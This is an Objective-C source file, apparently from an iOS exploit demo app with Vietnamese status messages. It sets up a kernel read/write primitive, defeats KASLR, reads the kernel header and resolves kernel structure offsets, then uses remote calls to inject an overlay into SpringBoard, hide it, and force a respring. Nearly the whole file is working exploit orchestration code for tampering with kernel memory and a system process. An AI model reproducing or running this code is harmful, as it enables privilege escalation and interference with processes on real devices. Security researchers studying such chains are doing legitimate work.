#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "krw_private.h"
#import "rc_compat.h"
#import "remotecall.h"

#import <mach-o/loader.h>

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        [NSFileManager.defaultManager createFileAtPath:path
                                              contents:nil
                                            attributes:nil];
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @try {
        [handle writeData:data];
    } @catch (__unused NSException *exception) {
    }
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuoOperation(BOOL runOverlay,
                            void (^report)(DemoPhase),
                            pid_t *remotePID)
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = NO;
    if (attached && runOverlay) {
        passed = krw_duo_remote_call(^(NSInteger stage) {
            if (report) ReportRemoteCallStage(report, stage);
        }, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    } else if (attached) {
        passed = krw_duo_getpid(remotePID, ^(NSString *line) {
            DemoLog(line);
        }, &error);
    }

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo %@ failed: %@",
            runOverlay ? @"RemoteCall" : @"getpid",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    return RunDuoOperation(YES, report, NULL);
}

static BOOL RunLegacy(void (^report)(DemoPhase))
{
    if (!rc_compat_init()) {
        DemoLog(@"legacy compatibility layout is unavailable");
        return NO;
    }

    const BOOL useSocket = krw_uses_socket_carrier();
    NSString *error = nil;
    if (!useSocket && !RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        if (report) ReportRemoteCallStage(report, stage);
    });

    NSString *endError = nil;
    if (!useSocket && !RCBulkSessionEnd(&endError)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session end failed; reboot before retrying: %@", endError]);
        return NO;
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void KRWSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        KRWInfo info = {0};
        NSString *layoutError = nil;
        uint32_t magic = 0;
        const RCDemoLayout *layout = NULL;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        info = krw_info();
        if (!krw_uses_socket_carrier()) {
            DemoLog(@"KRW SELFTEST socket carrier is not active");
            goto cleanup;
        }
        if (krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) !=
                KRWStatusOK || magic != MH_MAGIC_64) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST kernel header read failed: magic=%#x error=%@",
                magic, krw_last_error()]);
            goto cleanup;
        }
        if (!RCDemoResolveTarget(&layoutError) ||
            !(layout = RCDemoCurrentLayout())) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST layout failed: %@",
                layoutError ?: @"unknown error"]);
            goto cleanup;
        }
        DemoLog([NSString stringWithFormat:
            @"KRW SELFTEST PASS va=%u tro=%#x ast=%#x ctid=%#x guard=%#x action=%#x carrier=socket",
            layout->kernel_va_bits, layout->thread_t_tro,
            layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->exception_action_size]);
        passed = YES;

cleanup:;
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"KRW SELFTEST cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RCGetPIDSelfTestRun(void (^completion)(BOOL))
{
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        BOOL passed = NO;
        NSString *layoutError = nil;
        pid_t remotePID = -1;
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID init failed: %@", krw_last_error()]);
            goto cleanup;
        }

        if (!RCDemoResolveTarget(&layoutError) ||
            RCDemoCurrentTarget() != RCDemoTargetDuo) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID layout failed: %@",
                layoutError ?: @"42-bit Duo layout is unavailable"]);
            goto cleanup;
        }

        passed = RunDuoOperation(NO, nil, &remotePID);
        if (passed) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID SELFTEST PASS pid=%d carrier=socket", remotePID]);
        }

cleanup:;
        if (krw_duo_worker_io_quarantined()) {
            DemoLog(@"RC GETPID cleanup quarantined the worker; app retained and reboot required");
            return;
        }
        int cleanupStatus = krw_deinit();
        if (cleanupStatus != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:
                @"RC GETPID cleanup failed: %@", krw_last_error()]);
            passed = NO;
        }
        finish(passed);
    });
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"] ||
                [line containsString:@"KASLR and derived target cache accepted"] ||
                [line containsString:@"KASLR resolved"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:
                    @"KRW cleanup after initialization failure failed: %@",
                    krw_last_error()]);
            }
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        NSString *layoutError = nil;
        if (!RCDemoResolveTarget(&layoutError)) {
            DemoLog([NSString stringWithFormat:
                @"RemoteCall layout resolution failed: %@",
                layoutError ?: @"unknown error"]);
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        RCDemoTarget target = RCDemoCurrentTarget();
        BOOL duoRemoteCall = target == RCDemoTargetDuo;
        const RCDemoLayout *layout = RCDemoCurrentLayout();
        DemoLog([NSString stringWithFormat:
            @"RemoteCall layout=%@ va=%u proc_ro=%#x task=%#x threads=%#x "
             "tro=%#x ast=%#x ctid=%#x guard=%#x ipc=%#x/%#x/%#x name=%#x(%u)",
            duoRemoteCall ? @"duo" : @"legacy", layout->kernel_va_bits,
            layout->proc_ro, layout->proc_ro_task, layout->task_threads,
            layout->thread_t_tro, layout->thread_ast, layout->thread_ctid,
            layout->task_exc_guard, layout->task_itk_space,
            layout->ipc_space_table,
            layout->ipc_port_kobject, layout->proc_name[0],
            layout->proc_name_count]);

        pid_t springBoardPID = RCDemoPIDForName("SpringBoard");
        if (springBoardPID <= 1) {
            DemoLog(@"SpringBoard process lookup failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }
        DemoLog([NSString stringWithFormat:@"SpringBoard pid=%d",
            springBoardPID]);

        if (!duoRemoteCall && !krw_uses_socket_carrier() &&
            !RCBulkSessionAdmit(&layoutError)) {
            DemoLog(layoutError ?: @"bulk session admission failed");
            krw_deinit();
            report(DemoPhaseFailed);
            return;
        }

        BOOL passed = duoRemoteCall ? RunDuo(report) : RunLegacy(report);
        // Demo suspends and exits after Done. Restore the socket's six kernel
        // queue words before that exit; closing the live socket cannot do it.
        if (duoRemoteCall && krw_duo_worker_io_quarantined()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe worker");
            passed = NO;
        } else if (!duoRemoteCall && rc_session_unsafe()) {
            DemoLog(
                @"KRW cleanup skipped because RemoteCall retained an unsafe mutex; reboot required");
            passed = NO;
        } else {
            int cleanup = krw_deinit();
            if (cleanup != KRWStatusOK) {
                DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@",
                    krw_last_error()]);
                passed = NO;
            }
        }
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}

static dispatch_queue_t DemoWorkerQueue(void)
{
    static dispatch_queue_t queue;
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        queue = dispatch_queue_create("com.forcequit.demo.worker",
                                      DISPATCH_QUEUE_SERIAL);
    });
    return queue;
}

static BOOL gDemoEngineReady = NO;
static BOOL gDemoEngineUnsafe = NO;

static void DemoEmitLog(DemoLogBlock onLog, NSString *line)
{
    if (!line.length) return;
    DemoLog(line);
    if (onLog) onLog(line);
}

static BOOL DemoEnsureWarmLocked(DemoStatusBlock onStatus,
                                 DemoLogBlock onLog,
                                 NSString **outError)
{
    if (gDemoEngineUnsafe) {
        if (outError) *outError = @"Phiên trước chưa đóng an toàn — hãy khởi động lại máy";
        return NO;
    }
    if (gDemoEngineReady) {
        return YES;
    }

    if (onStatus) onStatus(DemoPhaseKASLR, @"Đang Khởi Tạo Kernel & KASLR...");
    int status = krw_init(^(NSString *line) {
        DemoEmitLog(onLog, line);
        if (!onStatus) return;
        if ([line containsString:@"downloading exact"]) {
            onStatus(DemoPhaseKASLR, @"Đang Tải Kernelcache Từ Apple...");
        } else if ([line containsString:@"disclosure and target derivation"]) {
            onStatus(DemoPhaseKASLR, @"Đang Quét KASLR...");
        } else if ([line containsString:@"KASLR and derived target cache accepted"] ||
                   [line containsString:@"KASLR resolved"]) {
            onStatus(DemoPhaseExploit, @"Đang Mở Socket Carrier...");
        }
    });
    if (status != KRWStatusOK) {
        NSString *err = krw_last_error() ?: @"krw_init thất bại";
        DemoEmitLog(onLog, [NSString stringWithFormat:@"krw_init failed: %@", err]);
        krw_deinit();
        if (outError) *outError = err;
        return NO;
    }

    NSString *layoutError = nil;
    if (!RCDemoResolveTarget(&layoutError)) {
        NSString *err = layoutError ?: @"Không giải được layout RemoteCall";
        DemoEmitLog(onLog, err);
        krw_deinit();
        if (outError) *outError = err;
        return NO;
    }

    KRWInfo info = krw_info();
    DemoEmitLog(onLog, [NSString stringWithFormat:
        @"Sẵn sàng: slide=%#llx socket=%d",
        info.kernelSlide, krw_uses_socket_carrier()]);
    gDemoEngineReady = YES;
    return YES;
}

static void DemoTeardownLocked(DemoLogBlock onLog)
{
    if (!gDemoEngineReady) return;
    if (RCDemoCurrentTarget() == RCDemoTargetDuo &&
        krw_duo_worker_io_quarantined()) {
        gDemoEngineUnsafe = YES;
        DemoEmitLog(onLog, @"Giữ trạng thái worker an toàn — cần reboot để chạy lại");
        return;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo && rc_session_unsafe()) {
        gDemoEngineUnsafe = YES;
        DemoEmitLog(onLog, @"Mutex chưa an toàn — cần reboot để chạy lại");
        return;
    }
    int cleanup = krw_deinit();
    gDemoEngineReady = NO;
    if (cleanup == KRWStatusOK) {
        DemoEmitLog(onLog, @"Đã đóng & khôi phục socket an toàn");
    } else {
        DemoEmitLog(onLog, [NSString stringWithFormat:
            @"KRW cleanup lỗi: %@", krw_last_error()]);
    }
}

void DemoWarmup(DemoStatusBlock onStatus, DemoLogBlock onLog)
{
    DemoStatusBlock statusCopy = [onStatus copy];
    DemoLogBlock logCopy = [onLog copy];
    dispatch_async(DemoWorkerQueue(), ^{
        NSString *err = nil;
        if (DemoEnsureWarmLocked(statusCopy, logCopy, &err)) {
            if (statusCopy) {
                statusCopy(DemoPhaseWarmReady,
                           krw_uses_socket_carrier() ?
                           @"Sẵn Sàng (Socket Nhanh)" : @"Sẵn Sàng");
            }
        } else if (statusCopy) {
            statusCopy(DemoPhaseFailed, err ?: @"Khởi tạo thất bại");
        }
    });
}

void DemoShowOverlay(DemoStatusBlock onStatus,
                     DemoLogBlock onLog,
                     DemoDoneBlock completion)
{
    DemoStatusBlock statusCopy = [onStatus copy];
    DemoLogBlock logCopy = [onLog copy];
    DemoDoneBlock doneCopy = [completion copy];
    dispatch_async(DemoWorkerQueue(), ^{
        NSString *err = nil;
        if (!DemoEnsureWarmLocked(statusCopy, logCopy, &err)) {
            if (statusCopy) statusCopy(DemoPhaseFailed, err ?: @"Khởi tạo thất bại");
            if (doneCopy) doneCopy(NO, err ?: @"Khởi tạo thất bại");
            return;
        }

        RCDemoTarget target = RCDemoCurrentTarget();
        BOOL duo = (target == RCDemoTargetDuo);
        pid_t sbPID = RCDemoPIDForName("SpringBoard");
        if (sbPID <= 1) {
            NSString *msg = @"Không tìm thấy tiến trình SpringBoard";
            DemoEmitLog(logCopy, msg);
            if (statusCopy) statusCopy(DemoPhaseFailed, msg);
            if (doneCopy) doneCopy(NO, msg);
            return;
        }

        if (!duo && !krw_uses_socket_carrier() && !RCBulkSessionAdmit(&err)) {
            DemoEmitLog(logCopy, err ?: @"Bulk session bị khóa");
            if (statusCopy) statusCopy(DemoPhaseFailed, err ?: @"Cần reboot máy");
            if (doneCopy) doneCopy(NO, err ?: @"Cần reboot máy");
            return;
        }

        void (^stageReporter)(DemoPhase) = ^(DemoPhase p) {
            if (!statusCopy) return;
            switch (p) {
                case DemoPhaseFind:
                    statusCopy(p, @"Đang Kết Nối SpringBoard...");
                    break;
                case DemoPhaseRemoteCall:
                    statusCopy(p, @"Đang Vẽ Overlay (1/3)...");
                    break;
                case DemoPhaseRemoteCall2:
                    statusCopy(p, @"Đang Vẽ Overlay (2/3)...");
                    break;
                case DemoPhaseRemoteCall3:
                    statusCopy(p, @"Đang Vẽ Overlay (3/3)...");
                    break;
                default:
                    break;
            }
        };

        BOOL ok = duo ? RunDuo(stageReporter) : RunLegacy(stageReporter);
        if (ok) {
            DemoEmitLog(logCopy, @"Đã bật Overlay trên SpringBoard thành công!");
            if (statusCopy) statusCopy(DemoPhaseDone, @"Đã Bật Overlay!");
            if (doneCopy) doneCopy(YES, @"Đã bật Overlay thành công");
        } else {
            if ((!duo && rc_session_unsafe()) ||
                (duo && krw_duo_worker_io_quarantined())) {
                gDemoEngineUnsafe = YES;
            }
            DemoEmitLog(logCopy, @"Bật Overlay thất bại");
            if (statusCopy) statusCopy(DemoPhaseFailed, @"Bật Overlay Thất Bại");
            if (doneCopy) doneCopy(NO, @"Bật Overlay thất bại");
        }
    });
}

void DemoHideOverlay(DemoStatusBlock onStatus,
                     DemoLogBlock onLog,
                     DemoDoneBlock completion)
{
    DemoStatusBlock statusCopy = [onStatus copy];
    DemoLogBlock logCopy = [onLog copy];
    DemoDoneBlock doneCopy = [completion copy];
    dispatch_async(DemoWorkerQueue(), ^{
        NSString *err = nil;
        if (!DemoEnsureWarmLocked(statusCopy, logCopy, &err)) {
            if (statusCopy) statusCopy(DemoPhaseFailed, err ?: @"Khởi tạo thất bại");
            if (doneCopy) doneCopy(NO, err ?: @"Khởi tạo thất bại");
            return;
        }

        if (RCDemoCurrentTarget() == RCDemoTargetDuo) {
            NSString *msg = @"Tắt trực tiếp chỉ hỗ trợ layout 39-bit — hãy dùng Respring";
            DemoEmitLog(logCopy, msg);
            if (statusCopy) statusCopy(DemoPhaseWarmReady, msg);
            if (doneCopy) doneCopy(NO, msg);
            return;
        }

        if (!rc_compat_init()) {
            NSString *msg = @"Không khởi tạo được rc_compat";
            if (statusCopy) statusCopy(DemoPhaseFailed, msg);
            if (doneCopy) doneCopy(NO, msg);
            return;
        }

        if (statusCopy) statusCopy(DemoPhaseHiding, @"Đang Tắt Overlay Trên SpringBoard...");
        const BOOL useSocket = krw_uses_socket_carrier();
        if (!useSocket && (!RCBulkSessionAdmit(&err) || !RCBulkSessionBegin(&err))) {
            DemoEmitLog(logCopy, err ?: @"Bulk session lỗi");
            if (statusCopy) statusCopy(DemoPhaseFailed, err ?: @"Bulk session lỗi");
            if (doneCopy) doneCopy(NO, err ?: @"Bulk session lỗi");
            return;
        }

        int removed = rc_hide_overlay(nil);

        if (!useSocket) {
            NSString *endErr = nil;
            RCBulkSessionEnd(&endErr);
        }

        if (removed >= 0) {
            NSString *msg = removed > 0 ?
                [NSString stringWithFormat:@"Đã Tắt %d Overlay!", removed] :
                @"Không Có Overlay Nào Đang Bật";
            DemoEmitLog(logCopy, msg);
            if (statusCopy) statusCopy(DemoPhaseWarmReady, msg);
            if (doneCopy) doneCopy(YES, msg);
        } else {
            if (rc_session_unsafe()) gDemoEngineUnsafe = YES;
            NSString *msg = @"Tắt Overlay Thất Bại";
            DemoEmitLog(logCopy, msg);
            if (statusCopy) statusCopy(DemoPhaseFailed, msg);
            if (doneCopy) doneCopy(NO, msg);
        }
    });
}

void DemoRespringSpringBoard(DemoStatusBlock onStatus,
                             DemoLogBlock onLog,
                             DemoDoneBlock completion)
{
    DemoStatusBlock statusCopy = [onStatus copy];
    DemoLogBlock logCopy = [onLog copy];
    DemoDoneBlock doneCopy = [completion copy];
    dispatch_async(DemoWorkerQueue(), ^{
        NSString *err = nil;
        if (!DemoEnsureWarmLocked(statusCopy, logCopy, &err)) {
            if (statusCopy) statusCopy(DemoPhaseFailed, err ?: @"Khởi tạo thất bại");
            if (doneCopy) doneCopy(NO, err ?: @"Khởi tạo thất bại");
            return;
        }
        if (RCDemoCurrentTarget() == RCDemoTargetDuo || !rc_compat_init()) {
            NSString *msg = @"Respring nhanh chỉ hỗ trợ thiết bị 39-bit";
            if (statusCopy) statusCopy(DemoPhaseFailed, msg);
            if (doneCopy) doneCopy(NO, msg);
            return;
        }
        if (statusCopy) statusCopy(DemoPhaseRespringing, @"Đang Respring SpringBoard...");
        const BOOL useSocket = krw_uses_socket_carrier();
        if (!useSocket && (!RCBulkSessionAdmit(&err) || !RCBulkSessionBegin(&err))) {
            if (statusCopy) statusCopy(DemoPhaseFailed, err ?: @"Bulk session lỗi");
            if (doneCopy) doneCopy(NO, err ?: @"Bulk session lỗi");
            return;
        }

        int rc = rc_respring(^{
            if (!useSocket) RCBulkSessionEnd(NULL);
            DemoTeardownLocked(logCopy);
        });

        if (rc == 0) {
            if (doneCopy) doneCopy(YES, @"Đang Respring...");
        } else {
            if (!useSocket) RCBulkSessionEnd(NULL);
            if (rc_session_unsafe()) gDemoEngineUnsafe = YES;
            if (statusCopy) statusCopy(DemoPhaseFailed, @"Respring Thất Bại");
            if (doneCopy) doneCopy(NO, @"Respring thất bại");
        }
    });
}

void DemoStopForBackground(dispatch_block_t completion)
{
    dispatch_block_t done = [completion copy];
    dispatch_async(DemoWorkerQueue(), ^{
        DemoTeardownLocked(nil);
        if (done) {
            dispatch_async(dispatch_get_main_queue(), done);
        }
    });
}
